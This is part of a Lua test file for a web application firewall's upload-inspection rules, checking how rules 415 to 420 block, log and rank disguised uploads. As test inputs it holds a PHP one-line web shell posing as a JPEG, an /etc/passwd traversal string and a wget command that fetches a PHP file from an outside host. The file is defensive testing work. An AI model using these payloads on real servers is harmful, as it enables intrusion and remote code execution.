  local B = "----pdf"
  local pdfmp = "--" .. B .. "\r\nContent-Disposition: form-data; name=\"_file[]\"; filename=\"Invoice.pdf\"\r\n" ..
    "Content-Type: application/pdf\r\n\r\n%PDF-1.7\n" .. string.rep("x", 3000) .. "<? echo $a; ?>" ..
    string.rep("y", 200) .. "\r\n--" .. B .. "--\r\n"
  local pdfline = "enc=mp bytes=3300 n=1 closed=1 past=0 F:_file__:.pdf:application/pdf:pdf:3250~av us=9"
  local c415 = req(pdfline, "/cpsess1/3rdparty/roundcube/", pdfmp)
  c415.headers = { ["Content-Type"] = "multipart/form-data; boundary=" .. B }
  c415.args = "_task=mail&_from=compose&_action=upload"
  c415.raw_uri = "/cpsess1/3rdparty/roundcube/?" .. c415.args
  c415.host = "webmail.example.gr"
  check(rule_hit(c415, 415) == nil, "check: 415 leaves a PDF's chance short tag alone on Roundcube's upload")
  local c415b = req(pdfline, "/upload.php", pdfmp)
  c415b.headers = c415.headers
  check(rule_hit(c415b, 415) ~= nil, "check: the same PDF elsewhere is 415's")
  local c415c = req(pdfline, "/cpsess1/3rdparty/roundcube/", pdfmp)
  c415c.headers, c415c.args, c415c.raw_uri = c415.headers, c415.args, c415.raw_uri
  check(rule_hit(c415c, 415) ~= nil, "check: Roundcube's path on an ordinary vhost is 415's")
  -- 419 and 418 on one body: 419 first, the headline
  local both = "enc=mp bytes=90000 n=2 closed=1 past=1 F:file:.php:image/jpeg:jpeg:1800~mm~av!php_tag " ..
    "f:x:-:-:text:40000!php_tag us=3"
  local _, br, _, ba, _, brid = waf.check(req(both, "/index.php"))
  check(ba == "block" and brid == 419 and br == "WAF_UPLOAD_CONTENT:FACTS_DISGUISE",
        "check: 419 runs before 418 (got " .. tostring(br) .. ")")
  -- the same body on the file editor's own path: its newcontent save
  check(rule_hit(req(EDITOR), 418) == nil, "check: the file editor's save on admin-ajax is no 418")
  check(rule_hit(req(nil, "/index.php"), 418) == nil, "check: no facts, no 418")
  check(rule_hit(req(EDITOR, "/wp-json/code-snippets/v1/snippets"), 418) == nil,
        "check: 418 stands down on a code editor endpoint")
  check(rule_hit(req(EDITOR, "/index.php", ""), 418) == nil, "check: no body read, no 418")
  local d = rule_hit(req(SHELL_JPG), 419)
  check(d and d.action == "block" and d.reason == "WAF_UPLOAD_CONTENT:FACTS_DISGUISE", "check: 419 block DISGUISE")
  -- 419 alone: the edge blocks with it as the headline.
  local hit, reason, _, action, _, rid = waf.check(req(SHELL_JPG))
  check(hit == true and action == "block" and rid == 419 and reason == "WAF_UPLOAD_CONTENT:FACTS_DISGUISE",
        "check: 419 alone blocks as the headline (got " .. tostring(reason) .. " " .. tostring(rid) .. ")")
  check(rule_hit(req(SHELL_JPG, "/wp-json/code-snippets/v1/snippets"), 419) == nil,
        "check: 419 stands down on a code editor endpoint")
  local _, _, _, na = waf.check(req(nil))
  check(na ~= "block", "check: no facts, no 419 block")
  -- Held (HoldAutoblock), it runs late: an armed block rule that also sees
  -- the request (401, a .php file name) keeps the headline and the ban.
  local B = "----cfmt"
  local mp = "--" .. B .. "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n" ..
             "Content-Type: image/jpeg\r\n\r\nGIF89a<?php system($_GET['c']); ?>\r\n--" .. B .. "--\r\n"
  local c = req(SHELL_JPG, "/upload.php", mp)
  c.headers["content-type"] = "multipart/form-data; boundary=" .. B
  local h2, r2, _, a2, _, rid2 = waf.check(c)
  check(h2 == true and a2 == "block" and rid2 ~= 419 and rid2 ~= nil,
        "check: an armed rule keeps the headline over held 419 (got " .. tostring(r2) .. " " .. tostring(rid2) .. ")")
  waf.set_rule("rule_body_facts_disguise", "logonly")
  local l = rule_hit(req(SHELL_JPG), 419)
  check(l and l.action == "logonly", "check: 419 set back to logonly logs only")
  local _, _, _, la = waf.check(req(SHELL_JPG))
  check(la ~= "block", "check: 419 logonly does not block (got " .. tostring(la) .. ")")
  waf.set_rule("rule_body_facts_disguise", "block")
  waf.set_rule("rule_body_facts_past", "disabled")
  check(rule_hit(req(EDITOR), 418) == nil, "check: 418 disabled")
  waf.set_rule("rule_body_facts_past", "logonly")
end

-- ── Rule 420: the body's own delimiter inside a file (glued=1) ───────────────
do
  local G = "enc=mp bytes=30000 n=2 closed=1 past=0 glued=1 F:a:.jpg:image/jpeg:jpeg:29000 f:t:-:-:text:4 us=3"
  check(waf.get_config().rule_body_facts_glued == "block", "420 ships block")
  check(P(G).glued == true and #P(G).parts == 2, "420: glued=1 parses, the parts too")
  check(P(G:gsub("past=0", "past=1 pm=1")).glued == true, "420: after pm=1")
  check(P((G:gsub(" glued=1", ""))).glued == false, "420: an older cfm-edge does not say")
  local hit, reason, _, action, _, rid = waf.check(req(G, "/upload.php"))
  check(hit == true and action == "block" and rid == 420 and reason == "WAF_UPLOAD_CONTENT:FACTS_GLUED",
        "check: 420 blocks (got " .. tostring(reason) .. " " .. tostring(rid) .. ")")
  check(rule_hit(req((G:gsub(" glued=1", "")), "/upload.php"), 420) == nil, "check: no glued, no 420")
  check(rule_hit(req(nil, "/upload.php"), 420) == nil, "check: no facts, no 420")
  check(rule_hit(req(G, "/upload.php", ""), 420) == nil, "check: no body read, no 420")
  check(rule_hit(req(G, "/wp-json/code-snippets/v1/snippets"), 420) ~= nil, "check: no endpoint is exempt from 420")
  -- a part named glued, or a value, is never the key
  check(P("enc=mp bytes=9 n=1 closed=1 past=0 f:glued:-:-:text:1 us=3").glued == false, "420: a field's name is not the key")
  -- 419 sees a shell openly sent in the same body: its headline
  local _, _, _, _, _, r2 = waf.check(req((SHELL_JPG:gsub("(past=%d)", "%1 glued=1")), "/upload.php"))
  check(r2 == 419, "check: 419 runs before 420 (got " .. tostring(r2) .. ")")
  -- nor does it take the headline from a rule that names a payload
  local engine = dofile("scripts/tests/waf_engine_stub.lua") -- 101 has no Lua
  engine.says(function(e) return { e.query:find("etc/passwd", 1, true) and { 101, "TRAVERSAL" } or nil } end)
  for _, want in ipairs({ { 101, "file=../../../../etc/passwd" },
                          { 331, "c=wget+http://198.51.100.9/a.txt+-O+/tmp/x.php" } }) do
    local cc = req(G, "/upload.php")
    cc.args = want[2]
    local _, _, _, aw, _, rw = waf.check(cc)
    check(aw == "block" and rw == want[1], "check: rule " .. want[1] .. " keeps the headline over 420 (got " .. tostring(rw) .. ")")
  end
  -- a logged-only 418 does not hide it
  local both = "enc=mp bytes=90000 n=2 closed=1 past=1 glued=1 F:a:.jpg:image/jpeg:jpeg:100 f:t:-:-:text:80000!php_tag us=3"
  waf.set_rule("rule_body_facts_past", "block")
  local _, _, _, a3, _, r3 = waf.check(req(both, "/upload.php"))
  check(a3 == "block" and r3 == 420, "check: 420 blocks where 418 only logs (got " .. tostring(a3) .. " " .. tostring(r3) .. ")")
  waf.set_rule("rule_body_facts_glued", "logonly")
  local l = rule_hit(req(G, "/upload.php"), 420)
  check(l and l.action == "logonly", "check: 420 set to logonly logs only")
  waf.set_rule("rule_body_facts_glued", "disabled")
  check(rule_hit(req(G, "/upload.php"), 420) == nil, "check: 420 disabled")
  waf.set_rule("rule_body_facts_glued", "block")
end

-- ── The pre-filter measurement ───────────────────────────────────────────────
do
  local clean = P("enc=ue bytes=200 n=2 closed=0 past=0 f:a:-:-:text:10 f:b:-:-:text:10 us=2")
  check(waf.body_facts_prefilter_miss(clean, { { waf_rule_id = 402 } }) == 402, "miss: 402 on clean facts")
  check(waf.body_facts_prefilter_miss(clean, { { waf_rule_id = 101 } }) == nil, "miss: not a body-PHP rule")
  check(waf.body_facts_prefilter_miss(P(EDITOR), { { waf_rule_id = 417 } }) == nil, "miss: the facts saw a marker")
  check(waf.body_facts_prefilter_miss(nil, { { waf_rule_id = 402 } }) == nil, "miss: not reported")
  local cut = P("enc=ue bytes=9000000 n=900 closed=0 past=0 f:a:-:-:text:1 f:b:-:-:te cut=1 us=900")
  check(waf.body_facts_prefilter_miss(cut, { { waf_rule_id = 402 } }) == nil, "miss: a cut line says nothing")
end

-- ── Rule 419 against the fixture cfm-edge's cfm_body runs too ─────────────────
-- scripts/tests/fixtures/rule419.txt is cfm-edge's
-- modules/cfm_body/tests/fixtures/rule419.txt, byte for byte: the module ranks
-- first (keeps in a long body's line) the part this rule blocks on
-- (cfm_body::rule419, 2026-12-19). One row = one file part.
do
  local fh = assert(io.open("scripts/tests/fixtures/rule419.txt", "r"))
  local n = 0
  local ln = 0
  for line in fh:lines() do
    ln = ln + 1
    local t = line:match("^%s*(.-)%s*$")
    if t ~= "" and t:sub(1, 1) ~= "#" then
      local class, ext, mm, hits, want = t:match("^(%S+)%s+(%S+)%s+([01])%s+(%S+)%s+([01])")
      check(class ~= nil, "rule419.txt line " .. ln .. " parses: " .. t)
      if class then
        local tok = "F:f:" .. (ext == "-" and "-" or ("." .. ext)) .. ":-:" .. class .. ":100"
          .. (mm == "1" and "~mm" or "")
          .. (hits == "-" and "" or ("!" .. hits:gsub(",", "+")))
        local got = det.detect_body_facts_disguise(P("enc=mp bytes=200 n=1 closed=1 past=0 " .. tok .. " us=1")) ~= nil
        check(got == (want == "1"), "rule419.txt line " .. ln .. " (" .. tok .. "): got " .. tostring(got))
        n = n + 1
      end
    end
  end
  fh:close()
  check(n >= 110, "rule419.txt: the whole fixture was read (" .. n .. " rows)")
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_body_facts_test: ok")
